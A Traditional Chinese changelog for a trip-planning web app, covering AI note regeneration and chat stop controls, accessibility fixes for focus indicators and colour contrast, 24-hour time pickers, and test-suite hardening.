- 行程筆記的舊儲存結構整條退場：每次開啟行程都會多打一次沒人使用的請求、每建一個新行程都會自動產生 5 筆空白紀錄，兩者都拿掉了。
- AI 助理不再能寫入該結構 —— 先前它「寫了但你看不到、還回報成功」的路徑已封死。

### Fixed
- 修正維運端點註解裡「每日檢查會自動呼叫」的過期說法（實際沒有；它是唯一的人工解鎖入口，不可刪）。

## [2.57.77] - 2026-07-28

### Added
- **行程 AI 聊天卡住時可以「停止等待」** —— 還在跑的訊息旁一直有停止鍵，按下去就放開輸入框、可以馬上再送下一句。誠實提醒：停止的是等待，不是 AI —— 它若已在動手，行程仍可能被改，完成後的回報還是會出現在對話裡。
- **沒人在處理的請求會被自動收掉** —— 排程器確定工作階段死掉時就地標記；就算整台排程機離線，聊天頁也會在停滯 100 分鐘後自己收屍。過去這種請求會永遠停在「處理中」，把整個聊天的輸入框鎖死。

### Fixed
- AI 完成得比停止晚時，它的回報不再被整包丟掉 —— 內容會補進對話，但不會讓已終結的請求復活。
- 使用者自己按的停止改用中性樣式，不再畫成紅色錯誤。

## [2.57.76] - 2026-07-28

### Fixed
- **行程筆記 AI 重新生成能正確套用** —— 行前須知、住宿建議與緊急聯絡不再回傳無法套用的敘述文字，並繼續保護人工維護、排除與去重規則。
- 生成逾時後可直接重試：系統會先停止舊一代生成並清理關聯 request，避免舊 queue 或 late completion 覆寫新內容。

## [2.57.75] - 2026-07-28

### Added
- **行程筆記 AI 可安全重新生成（#1213–#1215）** —— 行前須知、住宿在地建議與緊急聯絡各自追蹤生成狀態，可平行執行、逾時重試，完成後顯示新增、替換、保留人工、排除與略過摘要。
- AI 產生的項目刪除後會進入「已排除 N 項」清單；可查看並恢復單一項目，恢復後僅允許下次重新生成再次出現。
- AI 來源項目一經編輯即轉為人工維護，重新生成不會覆蓋或重複同主題；仍可手動交還 AI 維護。

### Changed
- AI 回呼改以 request/job linkage、generation 與 active status 驗證，嚴格解析 JSON，並以同類型原子替換及資料庫 guard 防止生成期間的人工編輯或排除被覆蓋。

## [2.57.74] - 2026-07-27

### Fixed
- **每日行程天氣重新顯示（#1208）** —— 天氣座標與名稱改讀現行 API 的 canonical `entry.master` POI，不再使用 v2.29.0 已退場的 `entry.location`／`entry.displayTitle`，並保留開始時間與相鄰地點去重規則。
- 無即時預報時不再整列消失：依 Day 顯示 Flutter 對齊的「天氣示意」，並區分無位置、超過 16 天、更新中、暫時失敗與無可用預報。
- 有即時資料時維持全天溫度／降雨範圍，且可用滑鼠、Enter 或 Space 展開完整 0:00–23:00 逐時預報。

## [2.57.73] - 2026-07-27

### Fixed
- **所有可調整時間固定為 24 小時制（#1210）** —— `TripTimePicker` 不再跟隨作業系統或瀏覽器的 `Intl hourCycle`；行程起訖、時間軸快速編輯、新增景點，以及航班、住宿與預約時間一律顯示並選擇 `00:00–23:59`，既有 `HH:MM` 儲存契約不變。

### Removed
- 移除 AM／PM 欄、12/24 小時轉換分支與已失效測試，並更新 Apple HIG 規格註明 #1210 取代 #1134 的舊決策。

## [2.57.72] - 2026-07-26

### Fixed
- **e2e fixture 不再帶第三方人名** —— `tests/e2e/api-mocks.js` 的第二條測試行程原本用一條**真實 prod 行程的 slug**，而那個 slug 帶著第三方的名字；這個 repo 是 public，pre-push 的 PII 掃描也會命中。9 處改成 `Demo`（沒有任何測試斷言 owner 字串，改名零風險），並在 fixture 上加註「不要為了跟 prod 一致抄真 slug 回來」。
- **`active-trip-continuity.spec.js` 等錯了信號（我上一版自己寫的 bug）** —— 它在 `toHaveURL` 通過後就 `goto('/chat')`，但把 active trip 寫進 localStorage 的是 `MapPage` 在**新頁面 render 之後**的 effect，兩者之間有一段窗口。機器空閒時窗口小、看起來是綠的；與另一份 playwright 同時跑就紅。改成 `expect.poll` 等 localStorage 真的寫入。**負載下實測：拿掉等待 4/4 紅、加回來 4/4 綠。**

### Changed
- **`tests/api/setup.ts` 的 migration 判定與併發結構**（**加固，不是已重現的 bug 的修正**）：
  - `hasMigratedSchema` 原本看 `trip_entries` 的形狀，而 `trip_entries` 建於 **0047**、migration 總數是 **90** —— 判定為「已遷移」時可能還缺 0048–0090 全部（`account_notification_preferences`、`poi_favorites` soft-delete 欄位、`users` 隱私同意欄位…）。改看最後一個 schema 變更（0088 的 `users.privacy_consent_at`）。
  - 「要不要跑 migration」的**決定**原本在 memoized promise **外面** `await` —— 兩個併發呼叫都能通過 `!__tp_migrated`、都停在那個 await 上，晚醒的那個會看到判定已成立而**直接返回、沒等完剩下的 migration**。決定已移進單一 memoized promise。
  - 回傳前加 post-condition：schema 不完整就當場拋出明確錯誤，而不是讓半套 schema 造成隨機的下游斷言失敗。
- **`unit-node` 的 `testTimeout` 5s（vitest 預設）→ 30s、`hookTimeout` → 60s**（**同樣是加固，假設未被證實**）。這個 project 裡有兩類會 spawn 真子程序的測試：12 個檔用 `createTestDb()` 起 Miniflare／workerd、`check-migration-safety.test.ts` 每個 case 建一個真 git repo。同一套 Miniflare 在 `vitest.config.api.mts` 早就設了 90s，只有這個 project 還在吃 5s 預設。

### 誠實記錄：兩支 unit flake 沒有重現
`check-migration-safety.test.ts` 與 `account-erasure.test.ts` 今天各自間歇失敗過（共 3 次），但**在 15+ 次嘗試裡沒有重現一次** —— 含單獨連跑 8 次、6 個並行程序、9 核 CPU 吃滿、與 playwright 同時跑、以及**把 timeout 改回 5s 再在重負載下跑兩次**（仍然全綠）。

所以上面兩項 `Changed` 是**基於閱讀程式碼找到的真實結構問題**，不是「已證明會修好那兩支」。支持 timeout 假設的只有間接證據：兩支各自失敗的那條都正好是該檔最慢的之一（`account-erasure` 那條 466ms 是全檔最慢）。**若日後再看到同樣的紅，請不要以為已經修過了。**

反過來，可重現的是 **e2e** 那組：與另一份 playwright 同時跑時 `map-bottom-tabs` 與 `trip-stack-scroll-sheet` 會 30s 逾時（純資源飢餓，非產品缺陷；CI 有 `retries: 2` 會吸收，本地 `retries: 0`）。本次沒有動它們 —— 加本地 retries 會把真 flake 一起遮掉。

## [2.57.71] - 2026-07-26

### Fixed
- **從行程內地圖切換行程後，active trip 沒有跟著走（#1140 story 1–3）** —— 在 `/trip/:id/map` 的 trip switcher 換到另一條行程，接著切到聊天 tab，畫面又跳回**舊的**那條。`MapPage.pickTrip` 只 `navigate()`，**完全沒有寫回 `ActiveTripContext`**（`ChatPage` / `GlobalMapPage` / `TripsListPage` 三頁都有寫回，只有它漏了）。改成掛在 `tripId` 上的 effect 而不是塞進 `pickTrip` —— 這樣**深連結**（直接開 `/trip/X/map`）也算數，與 `GlobalMapPage` 的做法一致。

### Added
- **`tests/e2e/active-trip-continuity.spec.js`** —— #1140 的 Testing Decisions 明寫要這兩支 e2e，但一直只有 unit：
  1. trip switcher **選另一條真的切過去**（先前 e2e 只把下拉打開給 axe 掃，掃完就結束、從沒點選）。斷言 URL 換到新行程而不是只看標題文字 —— 標題是 switcher 自己 render 的，它可以在 route 沒動的情況下就換掉文字，那是 bug 不是修好。
  2. **切 tab 帶著同一個 active trip + 重整後仍在**。**上面那個 bug 就是這支抓到的。**
  
  兩條非 e2e 不可：價值都在「跨頁後狀態還在」，而 jsdom 沒有真正的導覽，render 一次就結束。
- **`trip-title-switcher.test.tsx` 加整類守衛** —— 任何 render `<TripTitleSwitcher>` 的頁面都必須取用 `useActiveTrip()`。守的是類，不只這一次：新頁面掛上 switcher 卻忘了寫回，這裡會紅。3 個 mutation 驗過（含一個 meta：讓正則掃不到 renderer 也要紅）。

### #1140 全項重驗（22 story / 10 item）

程式碼裡有 `#1140 item N` 標記的都逐一查證過：item 1（行程明細 header 帳號圓圈）· 3（Day tab 比照 root tab 玻璃膠囊）· 4（桌機 `flex: 0 0 88px` 等寬 + `overflow-x` 可滑、無箭頭）· 6（手機 root font 106.25% → 1rem=17px）· 7（active trip 單一真相）· 8/9（`--nav-overlay-h` = 80px = 72 膠囊 footprint + 8 呼吸間距；膠囊實測 `padding 6×2 + min-height 46` = 58px，加 `bottom: 12px` 共佔 70px）· 10（`data-kb-open` + 膠囊滑出）。item 2（trip switcher 下拉點不開）由 `trip-title-switcher.test.tsx` 的「dropdown portal 到 body + fixed，逃離 titlebar `overflow:hidden` 裁切」鎖住 —— 那正是原 bug 的成因。item 5 已在票內撤除。

**唯一的實際缺口就是上面修掉的那個**，其餘 item 都已落地並有守衛。

## [2.57.70] - 2026-07-26

### Fixed
- **三個 `aria-modal="true"` 的覆蓋層沒有 focus trap（#1150 story 6）** —— 那個屬性是對輔助技術的**承諾**（這層外面的內容是 inert 的），瀏覽器不會替你實現：鍵盤使用者一路 Tab 就會走到被遮住的內容上，而螢幕閱讀器已經照屬性把那些藏起來了。**宣告了卻沒做，比不宣告更糟。**
  - `AccountSheet` —— 原本只有一個 window keydown 監聽 Escape。改接 `useSheetBehavior`，順帶修掉一個副作用：原本的 window 監聽會讓 sheet 內開的確認框按 Escape 時**連 sheet 一起關掉**（引擎有 `isTopSheet` gate）。
  - `DeveloperAppNewPage` 的 secret modal —— 接引擎並帶 `canDismiss: false`（`client_secret` 是 server 回應的一次性 state，一個誤按的 Escape 就永久丟失）。初始焦點刻意留在 panel 而非確認鈕 —— 一開就聚焦確認鈕的話，順手一個 Enter 會在使用者複製到 secret 之前關掉它。同時把 `role="dialog"` 從 backdrop 移到 panel 並補 `aria-label`（原本這個 dialog 沒有可及名稱）。
  - `TimelineRail` 的時間 popover —— **移除** `aria-modal`。它是錨定在 chip 旁的 popover：沒有 backdrop、底下時間軸完全可見可互動、點外面會關閉存檔。那個宣告是假的，正解是拿掉而不是硬加 trap。既有測試原本斷言 `aria-modal='true'`，把錯的宣稱鎖住了，一併更正。
- **收藏／備選的動作文案改「移除」（#1187）** —— `DESIGN.md` §Desktop CRUD Interaction 的動詞條款：移除＝解除關聯不銷毀資料，刪除＝真正銷毀。收藏解除的是 `poi_favorites` 關聯，**底層 POI 仍在 universal pool**；寫「刪除」會讓使用者以為 POI 被毀掉而不敢用。改了批次動作鈕、三則 toast、確認框標題與確認鈕，訊息也補上語意說明。備選的移除鈕 `aria-label` 原本寫「刪除」、與它自己的確認框「移除備選」不一致，一併對齊。
  - **確認框保留**（owner 2026-07-26 維持 W12：收藏移除照舊跳確認、無 undo）。動詞條款與 undo 是兩件事，兩者並存不矛盾 —— 守衛裡有一條專門鎖住「確認框還在」。
  - **不改的**：「刪除整個停留點」是真的銷毀 `trip_entries` row，動詞正確；testid `favorites-delete-selected` 刻意不改名（unit + e2e 都在用）。

### Added
- **`tests/unit/aria-modal-focus-trap.test.ts`** —— `aria-modal` ⇔ 引擎的雙向守衛，含一條「拿了 `handlePanelKeyDown` 卻沒掛到 `onKeyDown`」（那種寫法 grep 看起來合規、實際上 Tab 照樣跑出去）。5 個 mutation 驗過會轉紅。
- **`tests/e2e/a11y-axe.spec.js`：「帳號 sheet 的焦點真的關在裡面」** —— 真瀏覽器逐次 Tab、每步斷言焦點仍在 dialog 內。**這條不能寫在 unit**：jsdom 不做 sequential focus navigation，按 Tab 焦點根本不會動，寫在那裡會恆綠。反向驗過：拿掉 `onKeyDown` → 第 11 次 Tab 焦點跑出去、測試轉紅。
- **`tests/unit/favorites-remove-verb.test.ts`** —— 動詞守衛，7 個 mutation 驗過，含兩個反向情境（「確認框被拿掉」、「刪除停留點被誤改成移除」）。

### Changed
- **`DESIGN.md` §統一行為引擎**：立下「`aria-modal="true"` ⇔ 必須接引擎」的雙向規則表，並記錄三處修正。這條與同節既有的「桌機操作面板不接引擎」（#1166）一致 —— 那裡的第 3 點正是「focus trap 對非模態表面是錯的」，所以非模態表面本來就不該宣告 `aria-modal`。
- **`DESIGN.md` §Desktop CRUD Interaction 動詞條款**：「現況 UI 仍寫刪除、待對齊」→ 已對齊，並列出不改的兩項與其理由。

### 過程紀錄
- 守衛第一版有兩個誤判／弱點，都是 mutation 抓到的：(a) 只比對 `onKeyDown={handlePanelKeyDown}` 字面，把 `EditTripPage` 用 destructuring 改名（`handlePanelKeyDown: shiftPanelKeyDown`）的正確寫法誤判成違規；(b) 用 `includes('useSheetBehavior')` 判斷有沒有接引擎 —— **一個留著沒用的 import 就能讓守衛通過**，改成比對呼叫 `useSheetBehavior(`。

## [2.57.69] - 2026-07-26

### Fixed
- **語意色當狀態標示的文字色對比不足（#1176）已修** —— 觸發點 `SessionsPage` 的「目前」pill 實測 **2.35:1**（11px/700，門檻 4.5）。修法**不是把語意色壓深**：DESIGN.md §語意色的角色分離（依 HIG 立）明文「不要同色系淡底 + 同色系深字再去調色救對比」，因為那是把一個色相同時當 fill 又當 label —— HIG Color：「**apply color to the background rather than to symbols or text**」＋「**Avoid using the same color to mean different things**」。
- **11 條語意底上的文字改成 `--color-foreground`**：`SessionsPage` `.tp-pill-current`、`LoginPage` / `ForgotPasswordPage` / `SignupPage` 的 banner、`DeveloperAppsPage` / `DeveloperAppNewPage` 的 pill、`AlertPanel` `.is-warning`（含 title）、`CollabPanel` `.tp-collab-badge-owner`。中性字對四個 `-bg` 實測 **10.82–14.10**，而「壓深語意色字」那條路只有 4.59–4.60（剛好擦過門檻，底色日後動一點就破線）。
- **四個 `-bg` token 在淺深兩色系都改成不透明**（`success` / `warning` / `info` / `destructive`）。半透明底會跟父層合成 —— 同一顆 pill 在頁面底／卡片底／`accent-subtle` 列上實測 **4.60 / 4.36 / 4.12**，只有第一種過關。值＝原本的 `rgba()` 合成在頁面底色上的結果，所以最常見的那個外觀不變。真瀏覽器驗過：修好後三種父層底下都是 **11.52，一模一樣**。
- **`tests/unit/w5-glass-a11y.test.ts` 的 `mediaBlock()` 從固定 600 字元切片改成括號配對** —— 往 `prefers-contrast` 區塊多加幾行就會把 `--blur-glass` 推出視窗、斷言假紅。固定視窗只會造成假紅（斷言都是「必須存在」），但它會讓人誤以為改壞了東西。

### Added
- **`@media (prefers-contrast: more)` 的語意色加強階**（淺深各 3 顆）。HIG Color 要求自訂色「supply light and dark variants, **and an increased contrast option for each variant**」，而 `--color-success`（`#06A77D`）／`--color-warning`（`#F48C06`）**都是自訂色** —— Apple 系統色是 `#34C759` / `#FF8D28`。淺色 `#04503D` / `#6B3B00` / `#87240E`（8.03–8.19），深色 `#A8E0BE` / `#FFD9A6` / `#FFB9AB`（8.18–8.82）。
- **`tests/unit/semantic-color-contrast.test.ts`** —— 15 條守衛：`-bg` 必須不透明（下面所有數字的前提）、中性字疊四個 `-bg` ≥4.5、`-deep` 的兩個角色、`destructive` 偏離的數字下限、加強階兩邊齊備且都更高對比、call-site 掃全 `src/` 禁止同族語意色當文字（**含 `-deep`** —— 那正是本票第一版走錯的路）、裝飾例外的 `aria-hidden` 前提。**9 個 mutation 逐一驗過會轉紅。**

### Changed
- **`a11y-axe.spec.js` 登入工作階段頁的指紋斷言 → `expectNoSeriousCritical`**。原本是 `'color-contrast | .tp-pill | 2.35'`，刻意設計成「#1176 修好時會因指紋不符轉紅」的提醒機制 —— 提醒已兌現。反向驗證過：把修復退回，axe 在真 chromium 裡確實重新報 `color-contrast | .tp-pill`。
- **`DESIGN.md` §語意色的角色分離**：「待對齊 12 條」→ 已對齊，補上實測數字、4 條 `aria-hidden` 裝飾例外的清單、執法者位置，並修掉一個殘留的 `>` 破格。
- **`destructive` 當文字色記錄為刻意保留的偏離**，不是漏掉的違規 —— 紅字錯誤訊息是很強的慣例，底本來就不透明、實測淺色 4.85／深色 4.78 都過 4.5。但偏離的正當性完全建立在「還過 4.5」上，已鎖進守衛：破線就要改中性字，不是再調深。

## [2.57.68] - 2026-07-26

### Fixed
- **焦點框在 accent 實心底上看不見（#1182）已修** —— 深色實測 **1.00:1**（`--color-accent` 與 `--color-accent-fill` 同為 `#CBA06E`，焦點框字面上不存在）、淺色 1.46:1，都不到 WCAG 1.4.11（AA）的 3:1。修法是依 v2.57.67 拍板的 HIG 規則收斂機制，不是調色。
- **`--shadow-ring` 已刪除**，全庫 20 條慣例 A（`outline: none` + 自畫 `box-shadow`）遷到 `outline: 2px solid var(--color-focus-ring)` + `outline-offset: 2px` + 內帶 `box-shadow: 0 0 0 2px var(--color-background)`。依據是 HIG Accessibility 的「Rely on system-provided focus effects … create custom only if it's absolutely necessary」—— `outline` 就是系統機制，它接得到使用者的 System Settings accent 與 Full Keyboard Access 偏好。
- **6 條負 `outline-offset` 取正**（`-2px`×4、`-3px`×2）。負值把框畫進元件自己的 padding box，相鄰色又變回自家底色 —— 跟被否決的慣例 A 是同一個失效模式，「`outline-offset` 天生有間隙」只對正值成立。
- **`.tp-entry-action-time-select` 死 CSS 清除**（無任何 JSX 引用）。

### Added
- **`--color-focus-ring` —— 焦點框自己的角色**，與 `--color-accent` 分家（HIG Color 的 macOS 動態系統色表把 `Keyboard focus indicator color` 與 `Control accent` 列為兩個分開的條目）。淺 `#8A6038`（對底色 5.35:1）／深 `#E0BC90`（9.53:1）。深色刻意不用 `#CBA06E` —— 它與 `accent-fill` 同值。
- **`@media (prefers-contrast: more)` 的焦點色加強階**（淺 `#3D2610` 13.73:1／深 `#FFE8C8` 14.28:1）。HIG Color 要求自訂色「supply light and dark variants, **and an increased contrast option for each variant**」，而本 repo 的 `prefers-contrast` 區塊先前只處理玻璃模糊與 tabbar tint。
- **`tests/unit/focus-indicator.test.ts`** —— 9 條守衛（token 存在／對比／`--shadow-ring` 絕跡／無負 offset／顏色一律走 `--color-focus-ring`／加強階兩階且都更高對比／宣告語法合法／meta guard）。**8 個 mutation 逐一驗過會轉紅**，每次先確認突變真的套用。

### Changed
- **慣例 B 的 38 條收斂成單一顏色** —— 原本混用 `--color-accent` 31／`--color-foreground` 3／`--color-priority-high-dot` 2／`--color-destructive` 2。
- **`HourlyWeather` 的 `shadow-ring` utility → Tailwind 原生 `ring-2 ring-accent`**。`@theme` 的 token 會生成同名 utility class，那裡拿它標「現在這一小時」（不是焦點指示）—— 刪 token 會讓它靜默失效。產出的 CSS 等價（`.ring-accent{--tw-ring-color:var(--color-accent)}`）。
- **`tokens-css.test.ts` 的 #1158 守衛更新**：原本把 `box-shadow: var(--shadow-ring)` 列為認可的替代指示，那條已被 HIG 否決。現在認可的替代只剩表單輸入的 `border-color` 與清單／集合的 `background` highlight。
- **`DESIGN.md` §Focus Indicator 債務表改為遷移狀態，並做第三次分類修正** —— C（8 條表單光暈）與 C′（2 條）先前被記成債，實際上它們全落在真的 `input`／`textarea`／`select` 上，正是規則表列的表單輸入例外。真正遷移的只有 A 的 20 條。同時補上雙帶的數學理由：**沒有任何單一顏色能同時對頁面底色與 accent 實心底達到 3:1**（最好的候選淺色 `#6B4826` 對 fill 只有 1.48、深色 `#EFE3D0` 只有 1.88），所以「換個顏色就好」不存在。

## [2.57.67] - 2026-07-26

### Fixed
- **`DESIGN.md` 同時放著兩套互斥的焦點指示規格，已依 HIG 拍板收斂**：上一版只把矛盾**標記**成「待決」，那不叫修好。HIG Accessibility 明文「**Rely on system-provided focus effects** … create custom only if it's absolutely necessary」—— `outline` 就是系統機制本身，而 `outline: none` + 自畫 `box-shadow` 正是被勸阻的那一邊。**所以 HIG 有立場，這題不該掛待決。** §Focus Indicator 改寫成規則表：機制一律 `outline: 2px solid` + `outline-offset: 2px`，`--shadow-ring` 寫法標為**待遷移的既有債**（不是可選方案）。§Material & Effects 與 §Modal Dialogs 兩處指標同步。
- **焦點框顏色分家**：HIG Color 的 macOS 動態系統色表把 `Keyboard focus indicator color` 與 `Control accent` 列為**兩個分開的條目**，本 repo 壓成同一顆 `--color-accent` —— 這是矛盾的根。文件已定名 `--color-focus-ring`（token 實作在 #1182）。順帶記錄深色 `--color-accent` 與 `--color-accent-fill` **是同一個 hex `#CBA06E`**，所以焦點框在深色實心鈕上字面上不存在（實測 1.00:1）。
- **既有債重新分類（不只是重數）**：先前寫「兩套各 15 條、B 散在 7 個元件」。逐條看過後，把 38 條 `outline: none` 整批當成同一種東西**本身就是錯的分類** —— 拆開是 A（`--shadow-ring`）20、**C（`border-color` + 極淡 `accent-subtle` 光暈）8 —— 本檔從未記載過的第三套**、C′（只有 border-color）2、**highlight 3（不是債，正好是「清單／集合用 highlight」的現成先例）**、刻意抑制 3、表單例外 1。**真正要遷的是 30 條，不是 38 條。**
- **慣例 B 自己也有失效模式**：「`outline-offset` 天生有間隙」只對**正值**成立。全庫 38 條裡有 **6 條負值**（`-2px`×4、`-3px`×2）把框畫進元件自己的 padding box，相鄰色又變回自家底色 —— 跟慣例 A 同一個失效模式。規則表的「機制」列已補上 offset 必須為正。
- **差點誤報一條**：`.tp-rail-note-input:focus { outline: none; }` 看起來是「拿掉指示又不補」，但那個 textarea 只在編輯態掛載、恆有 accent 框 + 光暈，落在 §Accessibility 的表單輸入例外裡。已標明不是違規。
- **`aria-hidden` 純裝飾的合規框架講反了**，4 處已更正（`trips-list-accent-text.test.ts` ×2、`tokens-css.test.ts`、`EmailVerifyPendingPage.tsx`）：原本寫「依 WCAG 1.4.11，門檻是 3:1 而非 4.5:1」，但 1.4.11 把 pure decoration 列為**明文例外**、根本不適用 —— 3:1 是**自訂下限**。改寫後這個下限反而更站得住：它是「圖示哪天不再是裝飾」時唯一的緩衝（那時 1.4.11 真的適用、門檻正好 3:1，而現值只有 3.24）。**只動註解，斷言一行未改。**
- **§Accessibility 的對比規則從「一律 4.5:1」改成門檻表**（`≤17pt` 4.5 / `18pt` 3 / **任何尺寸 Bold 3**）。一律 4.5 會把大字與 Bold 誤判成不合格 —— 那正是 #1176 的事故機制（11px **Bold** 的門檻其實是 3:1，卻被當成 4.5 不合格而推導出要新造 token）。
- **新增 increased contrast 條並記錄落差**：HIG Color 要求自訂色「supply light and dark variants, **and an increased contrast option for each variant**」。實測 `tokens.css` 的 `prefers-contrast: more` 區塊**只處理玻璃模糊與 tabbar tint，一顆語意色、一個焦點色都沒碰**，而 `--color-success` / `--color-warning` 都是自訂色（非 Apple 系統色）。追蹤於 #1176。
- **`.claude/skills/design-review/SKILL.md` 的 large text 門檻寫成 `18px+`**，會把 18–23px 的一般文字誤判成合格 —— WCAG 是 **18pt（≈24px）或 14pt bold**。同處補上「純裝飾不適用任何門檻」。

### Changed
- **色值與現況校正**（權威是 `css/tokens.css`，文件是衍生）：§Semantic Colors 表 5 個錯誤 hex（`warning` 淺深、`info` 淺深、`destructive` 深）；dark `muted` 三個文件值 `#B89E84` / `#B5A08A` 統一為實際的 `#A1A1A6`；`error-bg` 從誤記的半透明 `rgba()` 改回實際的不透明 `#FDECEC`（這個差別是有意義的 —— §語意色的角色分離正是拿它當對照組）。
- **`README.md` 桌機 shell 尺寸過期**：`240px` + `min(780px, 40vw)` → 實際是 `--grid-3pane-desktop: 216px 1fr 1fr`；「TitleBar action 全 icon-only」已被 **W3（2026-07-24）推翻**，桌機現在是 icon + 文字 label。`TitleBarPrimaryAction.tsx` 的同一個過期說法一併更正。
- **`docs/plans/apple-hig-compliance/spec.md` 的 gap 清單時態**：那些清單寫在 W0–W15 收官**前**，時態是當時的現況。逐條回驗後，已收的用刪除線標掉並註明是哪張 W 票收的（帳號 tab→header 圓圈 W1、chevron 文字字元、marker/safe-area W10、時間選擇器 24h W11、整頁 reload W14），還開著的補上實測證據（橫向 inset 全站僅 1 處、px font-size 仍 68 處、Google zoom 鈕未套樣式）。並在檔頭註明 W5 保留玻璃膠囊、W8 保留 Enter 送出是 **owner 拍板與 HIG 相反的刻意保留**，不是未完成。

## [2.57.66] - 2026-07-26

### Fixed
- **`DESIGN.md` 有一條標錯成「WCAG 要求」的自訂規則，已更正**：裝飾圖示的例外原本寫「**依 WCAG 1.4.11 門檻是 3:1**」。那是錯的 —— 1.4.11 的適用條件是「識別 UI 元件所必需」與「理解內容所必需」，而 `aria-hidden`、旁邊已有文字標籤的純裝飾圖示**兩個都不觸發**，所以它**不在 1.4.11 範圍內**，標準的要求是「無」而不是「3:1」。我們仍自訂 3:1 作為視覺品質下限，但已標明那是**專案自訂、不是合規要求** —— 用合規名義推導會誤殺方案（2026-07-26 評估 #1176 時就這樣砍掉一個後來證明是 HIG 正解的方案）。
- **`≥5.0` 這個「家規」被當成合規事實用過，已標註**：HIG Accessibility 的表格是 `≤17pt 全部 4.5:1` / `18pt 全部 3:1` / **任何尺寸的 Bold 3:1**；WCAG 2.2 是 `4.5` / `3`。**`5.0` 在兩者都不存在。** 已在 §Day palette 該處寫明它是內部安全邊際，並明文禁止用「某 token 只有 4.2、不到 5.0」推導出必須新造 token。
- **標準引用更正**：焦點指示器的拘束力來自 **WCAG 1.4.11（AA）**，不是 2.4.11（那是 "Focus Not Obscured"，與對比無關）；「Focus Appearance」是 **2.4.13、Level AAA**。#1182 的 issue 引用過錯誤編號。

### Added
- **`DESIGN.md` 新增 §Focus Indicator（HIG 對齊中）—— 記錄一個此前沒人寫下來的矛盾**：全站有**兩套並存的焦點指示寫法，恰好各 15 條**（A：`outline: none` + `box-shadow: var(--shadow-ring)`；B：`outline: 2px solid` + `outline-offset`，且用了三種顏色）。本檔 §Material & Effects 記的是 A、§Modal Dialogs 的表格記的是 B —— **那不是筆誤，是各自忠實描述了分裂 codebase 的一半**，兩處現已互相交叉引用並標為待決。
- 同節記下 HIG 的兩條關鍵出處：macOS 動態系統色表把 **`Keyboard focus indicator color` 與 `Control accent` 列為兩個獨立角色**（而 repo 的 `--shadow-ring` 把它們壓成同一顆 token —— 這是矛盾的根）；以及 HIG 對焦點框幾何**完全沉默**（所以 `2px` 不是 HIG 來的，別宣稱它是）。附實測缺陷：ring 疊 accent 填色是**淺色 1.46、深色 1.00**（深色兩個 token 同 hex）。
- **`DESIGN.md` 新增 §語意色的角色分離（HIG）**：HIG Color 逐字「**apply color to the background rather than to symbols or text**」。狀態標示的正確組成是「語意色底 + **中性文字** + `aria-hidden` 語意色圓點／glyph」，不是「同色系淡底 + 同色系深字再調色救對比」。實測差距：中性字 **12.30:1** vs 壓深語意色字 ~5.x，且中性字**底色日後怎麼改都不會再壞**。這不是新規則 —— §行程一覽三色與 §AI聊天 avatar **已經各拍板過一次**，本節只是推廣到語意色。

### Changed
- **`docs/plans/apple-hig-compliance/spec.md` 的「success/warn 系統色」與實作不符，已記錄不掩蓋**：`--color-success` `#06A77D` 與 `--color-warning` `#F48C06` **都是自訂色**（Apple 是 `#34C759` / `#FF8D28`），只有 `--color-info` 真的遷到系統藍。後果有兩個且方向相反：HIG「避免重新定義**系統色**語意」那條字面上管不到自訂色；但 HIG 對自訂色另外要求「**supply … an increased contrast option for each variant**」，而本 repo 的 `prefers-contrast: more` 區塊只處理玻璃模糊與 tabbar tint、一顆語意色都沒碰 —— **那才是自訂色路線下真正的落差**。目前是兩邊都沒做完的中間狀態。

## [2.57.65] - 2026-07-26

### Fixed
- **v2.57.56 的 day 文字色有 7/10 從來沒上線過 —— production 產物實測抓到（#1168 回歸）**：淺色那組 `--day-text-1..10` 原本宣告在 `@theme` 裡，而 **Tailwind 4 會掃描原始檔決定 `@theme` 的變數要不要保留，掃不到的直接 tree-shake 掉**。`dayTextColor()` 是用 `var(--day-text-${n})` **動態組名字**的，掃描器看不到 → 上線的 CSS 裡淺色那組只剩 **3 個**。
- **存活的那 3 個是 1／4／5 —— 恰好是測試檔裡剛好寫死 `var(--day-text-1|4|5)` 字面值的那三個。** 也就是說「哪幾個顏色能上線」取決於測試檔碰巧提到哪幾個。深色那組全程完整，因為它在 plain `body.dark {}` 裡、不受 `@theme` 影響。
- 修法：把淺色那組移到 **plain `:root {}`**（與深色那組同樣不受 tree-shake 影響）。重新建置後 **20/20 全部存活**（修前 13/20）。`@theme` 原處留一句路標註解，防止有人再搬回去。
- **使用者影響**：地圖頁底部 entry card 的 day 序號與 `D1`／`D2` eyebrow，在**淺色模式**下有 7 天的顏色是失效的（`var()` 解不出來 → 落回繼承色）。因為落回的是高對比的前景色，**a11y 掃描抓不到**（也確實一路綠燈）—— 壞掉的是「每天一個顏色」的設計辨識，不是可讀性。

### Added
- **兩條守衛，補的是「守衛讀原始碼、出貨的是建置產物」這個洞**（`tests/unit/day-palette-text.test.ts`）：(1) `--day-text-*` 必須宣告在 plain `:root`、不得在 `@theme`；(2) 一般化 —— **凡是名字由 JS 動態組出來的 CSS 變數（`var(--x-${…})`）都不得放進 `@theme`**，掃 `src/lib/dayPalette.ts` 自動抽出前綴比對。兩條都做過 mutation（把 `--day-text-1` 搬回 `@theme` → 兩條都轉紅）。
- ⚠️ 這次的根本教訓寫進註解了：**同檔上面那些對比斷言讀的是原始碼，所以它們全綠、而出貨的東西是壞的。** 位置（宣告在哪個 block）才是決定它會不會上線的東西，值算得再準也沒用。

## [2.57.64] - 2026-07-26

### Changed
- **定案：桌機操作面板不接共用 sheet 引擎，維持自有實作（#1166，owner 2026-07-26）**。`DESIGN.md` 原本掛著「是**設計意圖、非已實作**；要不要真的接進引擎屬 map #1110 的落差」，現改寫為定案 + 三條可查證的理由：(1) **零增量** —— 引擎在 `modal:false` 下唯一提供「不鎖 body」，而桌機 body 本來就不是 scroller；(2) **會掉守衛** —— `OperationShell` 的 Escape 另有兩道引擎沒有的 guard（焦點在文字欄位時跳過、`:popover-open` 時跳過），面板裝的是多欄位表單，掉了第一道等於「在輸入框按 Esc 關掉整個面板」＝近似靜默丟資料；(3) **focus trap 對非模態表面是錯的** —— 非模態面板必須讓 Tab 走得出去到中欄（APG）。
- `useSheetBehavior` 的 `modal` option 標為**「保留能力、目前零消費者」**（全 src 無 `modal: false` 呼叫；2026-07-18 收斂計畫裡本來要承載它的 `FormPanel` wrapper 從未被建）。寫明它不是遺留待辦、不要因為沒人用就清掉。
